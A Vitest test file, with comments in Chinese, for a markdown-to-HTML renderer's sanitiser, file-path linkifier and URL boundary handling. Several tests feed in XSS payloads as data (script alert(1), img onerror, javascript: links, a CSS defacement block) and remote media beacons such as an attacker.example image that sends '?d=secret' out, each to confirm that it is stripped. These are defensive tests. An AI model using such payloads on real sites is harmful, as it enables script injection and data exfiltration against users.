// renderMarkdownHtml 单测：marked 单一渲染入口（全前端共用）。
// 关键契约：表格包 .md-table-wrap（宽表横向滚动不压列）、breaks 语义、
// 非 table 标签不受包装影响、raw HTML 消毒（2026-09-26 挂账高优 Canvas-#2）。
import { describe, expect, it } from 'vitest'
import { escapeHtml, renderMarkdownHtml } from '../markdown'

// ---- escapeHtml：v-html 渲染面异常降级路径的兜底原语（单一真相源）----
// 契约：&<>"' 全量转义（属性上下文也安全）；空值回空串；活动内容
// （script/事件属性）经转义后成为惰性纯文本。

describe('escapeHtml', () => {
  it('五个危险字符全量转义', () => {
    expect(escapeHtml(`&<>"'`)).toBe('&amp;&lt;&gt;&quot;&#39;')
  })

  it('script 标签转义后成惰性文本（不再有 <script 开标签）', () => {
    const out = escapeHtml('<script>alert(1)</script>')
    expect(out).toBe('&lt;script&gt;alert(1)&lt;/script&gt;')
    expect(out.toLowerCase()).not.toContain('<script')
  })

  it('img onerror 向量转义后引号不截断属性上下文', () => {
    const out = escapeHtml('<img src="x" onerror=\'alert(1)\'>')
    expect(out).toContain('&lt;img')
    expect(out).not.toContain('<img')
    expect(out).toContain('&quot;x&quot;')
  })

  it('空串/空值回空串', () => {
    expect(escapeHtml('')).toBe('')
  })

  it('普通文本直通不受影响', () => {
    expect(escapeHtml('普通中文与 English 123')).toBe('普通中文与 English 123')
  })
})

describe('renderMarkdownHtml', () => {
  it('表格包裹 .md-table-wrap（thead/tbody 结构保持）', () => {
    const html = renderMarkdownHtml('| a | b |\n|---|---|\n| 1 | 2 |')
    expect(html).toContain('<div class="md-table-wrap"><table>')
    expect(html).toContain('</table></div>')
    expect(html).toContain('<thead>')
    expect((html.match(/md-table-wrap/g) || []).length).toBe(1)
  })

  it('多表格各自包裹，互不嵌套错位', () => {
    const html = renderMarkdownHtml(
      '| a |\n|---|\n| 1 |\n\ntext\n\n| b |\n|---|\n| 2 |',
    )
    expect((html.match(/<div class="md-table-wrap"><table>/g) || []).length).toBe(2)
    expect((html.match(/<\/table><\/div>/g) || []).length).toBe(2)
    expect(html.indexOf('<div class="md-table-wrap"')).toBeLessThan(html.indexOf('text'))
  })

  it('非表格输出不受包装影响（代码块含 table 字样不被误包）', () => {
    const html = renderMarkdownHtml('```html\n<table><tr><td>x</td></tr></table>\n```')
    expect(html).not.toContain('<div class="md-table-wrap">')
    expect(html).toContain('&lt;table&gt;')
  })

  it('breaks=true：单换行成 <br>（聊天语义）', () => {
    expect(renderMarkdownHtml('a\nb', { breaks: true })).toContain('<br>')
  })

  it('breaks 缺省 false：单换行不成 <br>（文档语义）', () => {
    expect(renderMarkdownHtml('a\nb')).not.toContain('<br>')
  })

  // ---- 消毒闸（Canvas-#2）：marked 默认放行 raw HTML，模型漏包/被注入的
  // 活动内容必须在这里被剥掉；正常格式（链接/表格/代码）不受影响。 ----

  it('script 标签被剥除', () => {
    const html = renderMarkdownHtml('前文 <script>alert(1)</script> 后文')
    expect(html).not.toContain('<script')
    expect(html).not.toContain('alert(1)')
    expect(html).toContain('前文')
    expect(html).toContain('后文')
  })

  it('事件属性被剥除（img onerror 向量；data:image 内联源存活——远程媒体契约）', () => {
    const html = renderMarkdownHtml(
      '<img src="data:image/png;base64,iVBORw0KGgo=" onerror="alert(1)">',
    )
    expect(html).toContain('<img')
    expect(html).not.toContain('onerror')
    expect(html).not.toContain('alert(1)')
  })

  it('javascript: 链接 href 被中性化，普通链接保留', () => {
    const evil = renderMarkdownHtml('[点我](javascript:alert(1))')
    expect(evil.toLowerCase()).not.toContain('javascript:')
    const good = renderMarkdownHtml('[官网](https://example.com)')
    expect(good).toContain('href="https://example.com"')
  })

  it('iframe/object/embed 等活动嵌入被剥除', () => {
    const html = renderMarkdownHtml(
      '<iframe src="https://evil"></iframe><object data="x"></object><embed src="x">',
    )
    expect(html).not.toContain('<iframe')
    expect(html).not.toContain('<object')
    expect(html).not.toContain('<embed')
  })

  it('style 属性被剥除（expression/exfil 向量），强调等内联格式保留', () => {
    const html = renderMarkdownHtml('<b style="x:1">粗</b> 和 **强**')
    expect(html).not.toContain('style=')
    expect(html).toContain('<b>粗</b>')
    expect(html).toContain('<strong>强</strong>')
  })

  it('style 标签被剥除（BUG-20261113-154：DOMPurify 默认白名单放行 <style> 元素，FORBID_ATTR 只禁属性禁不了标签——页面级 CSS defacement 向量）', () => {
    const html = renderMarkdownHtml(
      '前文\n\n<style>body{display:none!important}#app{position:fixed;inset:0;background:#fff;z-index:99999}</style>\n\n后文',
    )
    expect(html.toLowerCase()).not.toContain('<style')
    expect(html).not.toContain('display:none')
    expect(html).toContain('前文')
    expect(html).toContain('后文')
  })

  // ---- 远程媒体剥离（BUG-20261115-033）：DOMPurify 默认放行远程/相对
  // src 的 img/video/audio——渲染即静默外呼（信标/外传）。仅 data:image/*
  // 存活；srcset 逐候选过滤、poster 摘属性、无源容器连体移除。 ----

  it('远程 http img 被整体移除，正文保留', () => {
    const html = renderMarkdownHtml(
      '前文\n\n<img src="https://attacker.example/beacon?d=secret">\n\n后文',
    )
    expect(html).not.toContain('<img')
    expect(html).not.toContain('attacker.example')
    expect(html).toContain('前文')
    expect(html).toContain('后文')
  })

  it('markdown 图片语法 ![alt](http) 同样被剥', () => {
    const html = renderMarkdownHtml('![外传](http://attacker.example/pixel)')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('attacker.example')
  })

  it('data:image 内联图存活（皮肤引擎 ALLOWED_DATA_URLS 同款契约）', () => {
    const html = renderMarkdownHtml('<img src="data:image/png;base64,iVBORw0KGgo=">')
    expect(html).toContain('<img')
    expect(html).toContain('data:image/png;base64,iVBORw0KGgo=')
  })

  it('同源相对路径 src 也被移除（可探达 gateway GET 端点）', () => {
    const html = renderMarkdownHtml('<img src="/api/internal/estop">')
    expect(html).not.toContain('<img')
    expect(html).not.toContain('/api/internal/estop')
  })

  it('video/audio 远程 src 被整体移除', () => {
    const html = renderMarkdownHtml(
      '<video src="https://attacker.example/v.mp4"></video><audio src="https://attacker.example/a.mp3"></audio>',
    )
    expect(html).not.toContain('<video')
    expect(html).not.toContain('<audio')
    expect(html).not.toContain('attacker.example')
  })

  it('video 子 source 远程源被剥，容器无源连体移除', () => {
    const html = renderMarkdownHtml(
      '<video><source src="https://attacker.example/v.mp4" type="video/mp4"></video>',
    )
    expect(html).not.toContain('<video')
    expect(html).not.toContain('attacker.example')
  })

  it('远程 poster 触发容器移除（poster 摘属性后无可用源）', () => {
    const html = renderMarkdownHtml('<video poster="https://attacker.example/p.jpg"></video>')
    expect(html).not.toContain('<video')
    expect(html).not.toContain('attacker.example')
  })

  it('track 远程字幕源被剥，无源 video 连体移除', () => {
    const html = renderMarkdownHtml('<video><track src="https://attacker.example/c.vtt"></video>')
    expect(html).not.toContain('<video')
    expect(html).not.toContain('attacker.example')
  })

  it('srcset 逐候选过滤：非法候选剔除、合法候选保留', () => {
    const html = renderMarkdownHtml(
      '<img srcset="https://attacker.example/1x.png 1x, data:image/gif;base64,R0lGOD= 2x">',
    )
    expect(html).not.toContain('attacker.example')
    expect(html).toContain('data:image/gif;base64,R0lGOD=')
    expect(html).toContain('<img')
  })

  it('srcset 全不安全 → 属性摘除且 img 死亡移除', () => {
    const html = renderMarkdownHtml(
      '<img srcset="https://a.example/1.png 1x, https://b.example/2.png 2x">',
    )
    expect(html).not.toContain('<img')
  })

  it('picture 内 source 远程 srcset 被剥，内联 img 存活', () => {
    const html = renderMarkdownHtml(
      '<picture><source srcset="https://attacker.example/x.png"><img src="data:image/png;base64,iVBOR="></picture>',
    )
    expect(html).not.toContain('attacker.example')
    expect(html).toContain('data:image/png;base64,iVBOR=')
  })

  it('无媒体 HTML 幂等直通（快路径不受影响）', () => {
    const html = renderMarkdownHtml('纯文本与 [链接](https://example.com) 不受媒体闸影响')
    expect(html).toContain('href="https://example.com"')
    expect(html).not.toContain('<img')
  })
})

// ---- 文件路径 linkify（问题 2：聊天里的文件路径可点击打开）----
// 契约：三类路径成链（Windows 绝对 / 带目录相对 / 白名单裸文件名）、
// 普通英文不成链、尾部标点不吞、<a> 内与 <pre> 代码块内跳过。

describe('renderMarkdownHtml linkify（文件路径）', () => {
  // 锚点属性序列化顺序固定：class → data-path → title（创建顺序），故
  // data-path 恒为第二属性，匹配到闭引号即可（后随 title）。
  const links = (html: string) => html.match(/<a class="file-link" data-path="[^"]*"/g) || []
  const paths = (html: string) =>
    [...html.matchAll(/data-path="([^"]*)"/g)].map((m) => m[1])

  it('Windows 绝对路径成链（含行内代码形态）', () => {
    const html = renderMarkdownHtml('报告已生成：`C:\\AI\\workspace\\reports\\总结.md`')
    expect(links(html).length).toBe(1)
    expect(paths(html)[0]).toBe('C:\\AI\\workspace\\reports\\总结.md')
  })

  it('带目录相对路径与裸白名单文件名成链', () => {
    const html = renderMarkdownHtml('见 docs/总结.md 与 README.md')
    expect(paths(html).sort()).toEqual(['README.md', 'docs/总结.md'])
  })

  it('带目录但非白名单扩展不成链（src/utils/markdown.ts）', () => {
    const html = renderMarkdownHtml('改了 src/utils/markdown.ts')
    expect(links(html).length).toBe(0)
  })

  it('普通英文与无扩展名相对 token 不成链', () => {
    const html = renderMarkdownHtml('and/or not a path v1.2 config_value')
    expect(links(html).length).toBe(0)
  })

  it('裸文件名只认白名单扩展名（evil.bat / run.ps1 不成链）', () => {
    const html = renderMarkdownHtml('附件 evil.bat 与 run.ps1')
    expect(links(html).length).toBe(0)
  })

  it('尾部标点不吞进链接（句号/右括号留在链外）', () => {
    const html = renderMarkdownHtml('报告在 reports/a.md。详情见 (notes/plan.md)。')
    expect(paths(html)).toContain('reports/a.md')
    expect(paths(html)).toContain('notes/plan.md')
    expect(html).toContain('</a>。')
  })

  it('已有链接内与代码块内不二次成链', () => {
    const html = renderMarkdownHtml(
      '[官网](https://example.com/C:\\x\\a.md) 与\n\n```\nC:\\no\\link.md\n```',
    )
    expect(paths(html)).not.toContain('C:\\x\\a.md')
    expect(paths(html)).not.toContain('C:\\no\\link.md')
  })

  it('多个路径各自成链且正文完整保留', () => {
    const html = renderMarkdownHtml('A.md 和 logs/run.log 都在')
    expect(links(html).length).toBe(2)
    expect(html).toContain('和')
    expect(html).toContain('都在')
  })

  it('SVG 内文本不 linkify（HTML-ns anchor 塞进 SVG 不渲染=路径字样凭空消失；保留原文）', () => {
    const html = renderMarkdownHtml(
      '<svg><text>见 docs/总结.md 节点</text></svg>',
    )
    expect(html).toContain('docs/总结.md')
    // svg 块内不得出现任何 <a（HTML 命名空间 anchor 在 SVG 里不可见）
    const svgBlock = html.slice(html.indexOf('<svg'), html.indexOf('</svg>'))
    expect(svgBlock).not.toContain('<a')
    // SVG 之外的 HTML 正文 linkify 照常
    const html2 = renderMarkdownHtml('<svg><text>x</text></svg>\n\n正文 reports/a.md')
    expect(paths(html2)).toEqual(['reports/a.md'])
  })
})

// ---- 锚规范化：markdown 链接语法 [label](path) 与纯文本路径同一真相源 ----
// 契约：scheme-less 路径 href 收编 file-link（剥 :行号）、http(s) 补
// target=_blank、页内锚点/mailto 不动、协议相对 // 与裸词解包为纯文本
// （消灭浏览器导航面）。

describe('renderMarkdownHtml 锚规范化（markdown 链接收编）', () => {
  const paths = (html: string) =>
    [...html.matchAll(/data-path="([^"]*)"/g)].map((m) => m[1])

  it('markdown 链接里的相对路径收编为 file-link（label 保留、href 摘除）', () => {
    const html = renderMarkdownHtml('[归档](.bug_hunter/HUNT/报告.md)')
    expect(paths(html)).toEqual(['.bug_hunter/HUNT/报告.md'])
    expect(html).toContain('>归档</a>')
    expect(html).not.toContain('href=')
    expect(html).toContain('title="打开文件"')
  })

  it('href 带 :行号 后缀 → data-path 剥离行号（用户实际案例形态）', () => {
    const html = renderMarkdownHtml(
      '[归档](.bug_hunter/HUNT/2026_11_26_320_发布标签全仓验证.md:1)',
    )
    expect(paths(html)).toEqual(['.bug_hunter/HUNT/2026_11_26_320_发布标签全仓验证.md'])
  })

  it('中文路径 href（marked encodeURI 百分号编码）解码后收编', () => {
    const html = renderMarkdownHtml('[报告](docs/发布标签全仓验证.md)')
    expect(paths(html)).toEqual(['docs/发布标签全仓验证.md'])
  })

  it('Windows 盘符路径 href：DOMPurify 上游整体摘除（无导航、label 保留，到不了收编层）', () => {
    // DOMPurify 的 URI 正则带 /i 旗标，`[^a-z]` 连大写字母一起排除——`C:`
    // 被当 scheme 拒绝，href 连属性一起消失。契约 = 不产生导航面也不产生
    // file-link（绝对路径 file-link 只来自纯文本 linkify arm）。
    const html = renderMarkdownHtml('[打开](C:\\AI\\workspace\\reports\\x.md)')
    expect(html).not.toContain('href=')
    expect(paths(html).length).toBe(0)
    expect(html).toContain('打开')
  })

  it('非白名单扩展 href（src/x.ts）不成 file-link', () => {
    const html = renderMarkdownHtml('[代码](src/utils/x.ts)')
    expect(paths(html).length).toBe(0)
    expect(html).not.toContain('href=')
  })

  it('https 链接补 target=_blank + rel noopener（不把 Dashboard 导航走）', () => {
    const html = renderMarkdownHtml('[官网](https://example.com)')
    expect(html).toContain('href="https://example.com"')
    expect(html).toContain('target="_blank"')
    expect(html).toContain('rel="noopener noreferrer"')
  })

  it('页内锚点不动', () => {
    const html = renderMarkdownHtml('[跳转](#section-1)')
    expect(html).toContain('href="#section-1"')
    expect(html).not.toContain('target="_blank"')
    expect(paths(html).length).toBe(0)
  })

  it('mailto: 不动', () => {
    const html = renderMarkdownHtml('[邮件](mailto:a@b.example)')
    expect(html).toContain('href="mailto:a@b.example"')
    expect(html).not.toContain('target="_blank"')
    expect(paths(html).length).toBe(0)
  })

  it('协议相对 // 解包为纯文本（导航面消灭、label 保留）', () => {
    const html = renderMarkdownHtml('[注入](//evil.example/x)')
    expect(html).not.toContain('<a')
    expect(html).not.toContain('href=')
    expect(html).toContain('注入')
  })

  it('裸词 href（非路径形态）解包为纯文本', () => {
    const html = renderMarkdownHtml('[foo](bar)')
    expect(html).not.toContain('<a')
    expect(html).toContain('foo')
  })

  it('解包出的路径文本被 linkify 收编（unwrap 与 linkify 两 pass 串联）', () => {
    const html = renderMarkdownHtml('[docs/总结.md](占位词)')
    expect(paths(html)).toEqual(['docs/总结.md'])
  })

  // ---- 广度面：锚规范化对所有锚产生形态一视同仁（marked 各种产出通路）----

  it('尖括号 autolink <https://x> 补 target（不导航走页面）', () => {
    const html = renderMarkdownHtml('文档见 <https://example.com/a>')
    expect(html).toContain('href="https://example.com/a"')
    expect(html).toContain('target="_blank"')
    expect(html).toContain('rel="noopener noreferrer"')
  })

  it('引用链接（reference link）同样补 target', () => {
    const html = renderMarkdownHtml('[官网][1]\n\n[1]: https://example.com')
    expect(html).toContain('href="https://example.com"')
    expect(html).toContain('target="_blank"')
  })

  it('raw HTML 锚（非 markdown 语法）同样收编——同一真相源不分语法', () => {
    const html = renderMarkdownHtml('<a href="docs/x.md">说明</a>')
    expect(paths(html)).toEqual(['docs/x.md'])
    expect(html).toContain('>说明</a>')
    expect(html).not.toContain('href=')
  })

  it('带 title 的链接收编后 title 覆写为「打开文件」', () => {
    const html = renderMarkdownHtml('[x](y.md "原标题")')
    expect(paths(html)).toEqual(['y.md'])
    expect(html).toContain('title="打开文件"')
    expect(html).not.toContain('原标题')
  })

  it('加粗包裹的链接（strong > a.file-link）收编不受层级影响', () => {
    const html = renderMarkdownHtml('**[归档](x.md)**')
    expect(paths(html)).toEqual(['x.md'])
    expect(html).toContain('<strong>')
  })

  it('列表项里的链接收编', () => {
    const html = renderMarkdownHtml('- 第一条\n- [报告](reports/a.md)\n- 第三条')
    expect(paths(html)).toEqual(['reports/a.md'])
  })

  it('单消息混合形态三臂各归其位（https/path/裸词）', () => {
    const html = renderMarkdownHtml('[外网](https://a.example) [文件](x.md) [裸](word)')
    expect(html).toContain('href="https://a.example"')
    expect(html).toContain('target="_blank"')
    expect(paths(html)).toEqual(['x.md'])
    expect(html).not.toContain('href="word"')
    expect(html.match(/<a /g)?.length).toBe(2)
  })

  it('breaks:true 聊天语义下收编行为一致', () => {
    const html = renderMarkdownHtml('完成 [归档](logs/a.log:2)', { breaks: true })
    expect(paths(html)).toEqual(['logs/a.log'])
  })

  it('非 ASCII 未知协议 href 解包（DOMPurify 会摘 scheme，label 保留兜底）', () => {
    const html = renderMarkdownHtml('[应用](myapp://open/x)')
    expect(html).not.toContain('href=')
    expect(html).toContain('应用')
  })

  it('坏编码 href（%zz 非法百分号序列）解包——decode 失败按不可信处理', () => {
    const html = renderMarkdownHtml('[x](50%zz.md)')
    expect(html).not.toContain('<a')
    expect(html).not.toContain('href=')
    expect(html).toContain('x')
  })

  it('origin 绝对路径 href（/api/x.md）同样收编——消灭同源导航面（fs.open 诚实兜底）', () => {
    const html = renderMarkdownHtml('[接口](/api/share/x.md)')
    expect(paths(html)).toEqual(['/api/share/x.md'])
    expect(html).not.toContain('href=')
  })

  it('大写 HTTPS 协议同样补 target（scheme 判定大小写不敏感）', () => {
    const html = renderMarkdownHtml('[官网](HTTPS://example.com/a)')
    expect(html).toContain('href="HTTPS://example.com/a"')
    expect(html).toContain('target="_blank"')
    expect(html).toContain('rel="noopener noreferrer"')
  })

  it('空标签链接 [](x.md) 收编后回填路径文本（与纯文本 arm 同源，不产生隐形可点区）', () => {
    const html = renderMarkdownHtml('前文 [](x.md) 后文')
    expect(paths(html)).toEqual(['x.md'])
    expect(html).toContain('>x.md</a>')
    expect(html).toContain('title="打开文件"')
  })

  // ---- SVG 命名空间（真 Chromium 实证的 TypeError 回归锁）----
  // querySelectorAll('a[href]') 跨命名空间命中 SVG <a>；SVGElement.className
  // 是只读 WebIDL 属性，ES module 严格模式下 `a.className = ...` 抛 TypeError
  // （Chrome: "Cannot set property className of #<SVGElement> which has only a
  // getter"）——jsdom 不复现抛错，本组测试钉行为契约：SVG anchor 不抛、同收
  // 编（去 href 消灭导航面 + data-path 就位供事件委托命中）。

  it('SVG anchor scheme-less 路径 href 同样收编且不抛（className 赋值命名空间安全）', () => {
    const html = renderMarkdownHtml(
      '<svg><a href="docs/x.md"><text>流程图节点</text></a></svg>',
    )
    expect(paths(html)).toEqual(['docs/x.md'])
    expect(html).not.toContain('href=')
    expect(html).toContain('class="file-link"')
    expect(html).toContain('流程图节点')
  })

  it('SVG anchor https href 补 target 不抛', () => {
    const html = renderMarkdownHtml(
      '<svg><a href="https://example.com"><text>外链</text></a></svg>',
    )
    expect(html).toContain('href="https://example.com"')
    expect(html).toContain('target="_blank"')
    expect(html).not.toContain('file-link')
  })

  it('SVG anchor 非 linkable href（裸词）解包不抛', () => {
    const html = renderMarkdownHtml(
      '<svg><a href="word"><text>标签</text></a></svg>',
    )
    expect(html).not.toContain('href=')
    expect(html).toContain('标签')
  })
})

// ---- URL 与路径识别边界（2026-12-28 撕裂修复，v3）----
// 三防线契约（真相源 markdown.ts「管线纪律」注释）：
// 1. URL 结构段整段占位——URLISH_SPAN_RE 是 URL 通道与禁区的单一提取器
//    （scheme:// 或 host:port 起头整段认领），路径臂只扫段外 gap，互斥由
//    区间计算保证，纵深防线 isLinkablePath 兜互斥失灵；
// 2. 外链判定 = http(s)/ftp + 双分隔符（/ \ 任意组合）+ 主体 host 起头字符
//    （marked autolink 同款 scheme 集与口径）——单分隔符形态、其他 scheme、
//    host:port、裸/残缺 scheme 一律禁区不碰不包；
// 3. 丢头尾巴不成链——POSIX 根 / UNC / home 词头的相对命中只是尾巴
//    （相对解析必落空），省略号/变量前缀照常。
// 原始腐蚀形态：盘符臂是裸子串 matchAll，在 http:// 的 `p:` 处命中
// （单字母+冒号+斜杠），把网页 URL 撕成 p://… file-link（点击走 fs.open
// 打不开）；第二腐蚀源：normalizeAnchors 把带 scheme 的 href（ftp://…）
// 落 scheme-less 桶误收编 file-link。

describe('URL 与路径识别边界（2026-12-28 撕裂修复）', () => {
  const paths = (html: string) => [...html.matchAll(/data-path="([^"]*)"/g)].map((m) => m[1])
  const extLinks = (html: string) =>
    [...html.matchAll(/<a href="([^"]*)" target="_blank"/g)].map((m) => m[1])

  it('行内代码包裹的 http URL：整体成外链，不撕成 p:// file-link（原始腐蚀形态）', () => {
    const html = renderMarkdownHtml('服务地址是 `http://123.123.123.1:8080/api`')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('http://123.123.123.1:8080/api')
  })

  it('纯文本 http URL 含白名单扩展名（.md）：URL 整体消费，file.md 不成 file-link', () => {
    const html = renderMarkdownHtml('文档在 http://evil.com/README.md 请查阅')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('http://evil.com/README.md')
  })

  it('URL 与盘符路径并存（空格分隔）：外链和 file-link 各归各', () => {
    const html = renderMarkdownHtml('线上 http://example.com/status 本地 C:\\Temp\\a.md')
    expect(extLinks(html)).toContain('http://example.com/status')
    expect(paths(html)).toEqual(['C:\\Temp\\a.md'])
  })

  it('同一文本节点内 scheme 禁区与盘符路径并存：各归各（同节点区间互斥）', () => {
    // 单个行内代码 = 单文本节点：myapp:// 段禁区占位，同节点的盘符路径照常
    // 成链——computeLinkSpans 的 gap 切分实测。
    const html = renderMarkdownHtml('镜像 `myapp://evil.com/file.md 和 C:\\Temp\\a.md` 同看')
    expect(paths(html)).toEqual(['C:\\Temp\\a.md'])
    expect(html).not.toContain('href=')
    expect(html).toContain('myapp://evil.com/file.md')
  })

  it('URL 邻接中文逗号：marked autolink 固有边界（连字吞进 href，非本次回归，已知残留）', () => {
    // marked 的 autolink 尾标点回退不含中文标点——`，本地` 被吞进 URL。
    // 修复前行为相同（归 marked），本次不碰 marked 内部；危害面 = 外链
    // 404（仍是网页导航），不撕 file-link。与 T3 CJK 尾部边界同族。
    const html = renderMarkdownHtml('线上 http://example.com/status，本地 C:\\Temp\\a.md')
    expect(paths(html)).toEqual(['C:\\Temp\\a.md'])
    expect(html).toContain('href="http://example.com/status')
    expect(html).toContain('target="_blank"')
  })

  it('URL 尾部中文句号：裁尾还原标点（行内代码形态，裁剪归我方通道）', () => {
    const html = renderMarkdownHtml('见 `http://example.com/a。`')
    expect(extLinks(html)).toContain('http://example.com/a')
    expect(html).toContain('。')
  })

  it('URL 内平衡括号（维基形态）完整保留；正文括号仍裁', () => {
    const keep = renderMarkdownHtml('条目 `http://example.com/A_(b)` 引用')
    expect(extLinks(keep)).toContain('http://example.com/A_(b)')
    const trim = renderMarkdownHtml('条目 `http://example.com/a)` 引用')
    expect(extLinks(trim)).toContain('http://example.com/a')
  })

  it('URL 内平衡方括号（引用形态）完整保留；正文方括号仍裁（BUG-20261228-099：回补只认 ) 的撕裂）', () => {
    const keep = renderMarkdownHtml('条目 `http://example.com/a[1]` 引用')
    expect(extLinks(keep)).toContain('http://example.com/a[1]')
    expect(keep).not.toContain('</a>]')
    const mixed = renderMarkdownHtml('条目 `http://example.com/a([1])` 引用')
    expect(extLinks(mixed)).toContain('http://example.com/a([1])')
    const body = renderMarkdownHtml('条目 `http://example.com/a]` 引用')
    expect(extLinks(body)).toContain('http://example.com/a')
  })

  it('URL 内平衡花括号（模板形态）完整保留；正文花括号仍裁（BUG-20261228-102：} 臂同族漏网）', () => {
    const keep = renderMarkdownHtml('条目 `http://wiki.example/Template:X{{v}}` 引用')
    expect(extLinks(keep)).toContain('http://wiki.example/Template:X{{v}}')
    const body = renderMarkdownHtml('条目 `http://x/a}` 引用')
    expect(extLinks(body)).toContain('http://x/a')
  })

  it('URL 内平衡全角括号（百科消歧义形态）完整保留（BUG-20261228-102：全角）臂漏网致指向错误词条）', () => {
    const keep = renderMarkdownHtml('条目 `https://baike.baidu.com/item/算法（计算机术语）` 详见')
    expect(extLinks(keep)).toContain('https://baike.baidu.com/item/算法（计算机术语）')
    expect(extLinks(keep)).not.toContain('https://baike.baidu.com/item/算法"')
  })

  it('URL 内平衡全角方括号（【】）与书名号（《》）完整保留（BUG-20261228-102 同族收编）', () => {
    const bracket = renderMarkdownHtml('视频 `https://site.com/视频【第3集】` 在此')
    expect(extLinks(bracket)).toContain('https://site.com/视频【第3集】')
    const guillemet = renderMarkdownHtml('见 `https://site.com/书名《X》` 条目')
    expect(extLinks(guillemet)).toContain('https://site.com/书名《X》')
  })

  it('URL 内混合 ASCII 与全角括号嵌套完整保留；正文全角闭合括号仍裁（BUG-20261228-102 负面面）', () => {
    const mixed = renderMarkdownHtml('条目 `http://x/a（[1]）` 引用')
    expect(extLinks(mixed)).toContain('http://x/a（[1]）')
    const body = renderMarkdownHtml('条目 `https://baike.baidu.com/item/算法）` 引用')
    expect(extLinks(body)).toContain('https://baike.baidu.com/item/算法')
  })

  it('行内代码里的 ftp:// 段：双分隔符外链（v3：ftp 纳入外链集，marked autolink 同款 scheme 集）', () => {
    const html = renderMarkdownHtml('镜像在 `ftp://evil.com/file.md`')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('ftp://evil.com/file.md')
  })

  it('纯文本 p://y/file.md：单字母+:// 按盘符形态成 file-link（v3 恢复旧行为）', () => {
    const html = renderMarkdownHtml('资源在 p://y/file.md')
    expect(paths(html)).toEqual(['p://y/file.md'])
    expect(html).not.toContain('href=')
  })

  it('autolink 的 ftp:// URL（href 在场）：外部地址待遇，不收编 file-link（第二腐蚀源）', () => {
    const html = renderMarkdownHtml('<ftp://evil.com/file.md>')
    expect(paths(html)).toEqual([])
    expect(html).toContain('href="ftp://evil.com/file.md"')
    expect(html).toContain('target="_blank"')
  })

  it('authored 链接 [x](ftp://evil.com/file.md)：外链待遇不收编', () => {
    const html = renderMarkdownHtml('[x](ftp://evil.com/file.md)')
    expect(paths(html)).toEqual([])
    expect(html).toContain('href="ftp://evil.com/file.md"')
    expect(html).toContain('target="_blank"')
  })

  it('DOMPurify 摘 href 后的死锚（[x](p://y)）：解包为纯文本（假可点击观感消灭）', () => {
    const html = renderMarkdownHtml('[x](p://y)')
    expect(html).not.toContain('<a')
    expect(html).not.toContain('href=')
    expect(html).toContain('x')
  })

  it('纯文本 C:\\Temp\\报.md 仍成 file-link（负向后行不伤正例）', () => {
    const html = renderMarkdownHtml('报告在 C:\\Temp\\报.md')
    expect(paths(html)).toEqual(['C:\\Temp\\报.md'])
  })

  it('CJK 紧邻盘符（打开C:\\Temp\\日志.txt）仍成链——负向后行只拦 ASCII 词字符', () => {
    const html = renderMarkdownHtml('打开C:\\Temp\\日志.txt')
    expect(paths(html)).toEqual(['C:\\Temp\\日志.txt'])
  })

  it('裸 URL：marked autolink 先行，外链正常（对照基线不变）', () => {
    const html = renderMarkdownHtml('见 https://example.com/docs 参考')
    expect(extLinks(html)).toContain('https://example.com/docs')
    expect(paths(html)).toEqual([])
  })

  it('相对路径与中文文件名不受 URL 批影响（对照基线不变）', () => {
    const html = renderMarkdownHtml('见 docs/总结.md 与 ./reports/x.log')
    expect(paths(html).sort()).toEqual(['./reports/x.log', 'docs/总结.md'])
  })

  // ---- v3 外链判定面：双分隔符 + host 起头（marked 同款口径）----

  it('行内码反斜杠分隔 URL（https:\\\\x.md）：双分隔符成外链（\\ 与 / 同权）', () => {
    // 行内码不反转义，字面双反斜杠保留——特殊 scheme 下浏览器把 \ 当 / 解析。
    const html = renderMarkdownHtml('站点 `https:\\\\x.md` 直达')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('https:\\\\x.md')
  })

  it('行内码 JSON 转义残留（https:\\/\\/x.md）：双分隔符成外链', () => {
    const html = renderMarkdownHtml('站点 `https:\\/\\/x.md` 直达')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('https:\\/\\/x.md')
  })

  it('纯文本 https:\\\\x.md：markdown 反转义成单反斜杠 → 单分隔符禁区', () => {
    const html = renderMarkdownHtml('站点 https:\\\\x.md 直达')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('https:\\x.md')
  })

  it('autolink 不认的 URL（http://[::1]:8080/a.txt）：我方通道兜底成外链', () => {
    // marked autolink 的 host 类不含 `[`，IPv6 形态它不接手——URL 结构段
    // 整段占位后按同一外链判定兜底，行为与 autolink 接手时一致。
    const html = renderMarkdownHtml('服务 http://[::1]:8080/a.txt 在跑')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('http://[::1]:8080/a.txt')
  })

  it('IDN 域名（https://例子.com）：不链——host 起头字符集与 marked 同款（已知边界）', () => {
    const html = renderMarkdownHtml('站点 https://例子.com/docs 说明')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('裸/残缺 scheme 不成链：http:// 截断', () => {
    const html = renderMarkdownHtml('地址是 http:// 没了')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('http://')
  })

  it('多分隔符 run（http:///x.md）：WHATWG 跳多余分隔符归一可达，兜底成外链', () => {
    // 浏览器实证：new URL('http:///x.md') = http://x.md/（special authority
    // ignore slashes 跳过多余分隔符）——marked 不接手，本通道按同一 host-start
    // 口径兜底（run 后有 host 起头字符即链）。
    const html = renderMarkdownHtml('地址 http:///x.md 多斜杠')
    expect(paths(html)).toEqual([])
    expect(extLinks(html)).toContain('http:///x.md')
  })

  it('裸/残缺 scheme 不成链：http://， CJK 标点被尾段吞进后主体为空', () => {
    const html = renderMarkdownHtml('地址 http://，后续')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('单分隔符 URL 禁区：http:/example.com（marked 不自动链接，不自作主张）', () => {
    const html = renderMarkdownHtml('地址 http:/example.com/docs/report.md 孤斜杠')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('http:/example.com/docs/report.md')
  })

  it('file:/ 单分隔符形态禁区：不把 C:/Temp 收编成 file-link', () => {
    const html = renderMarkdownHtml('文件 file:/C:/Temp/a.md 在这')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('file:/C:/Temp/a.md')
  })

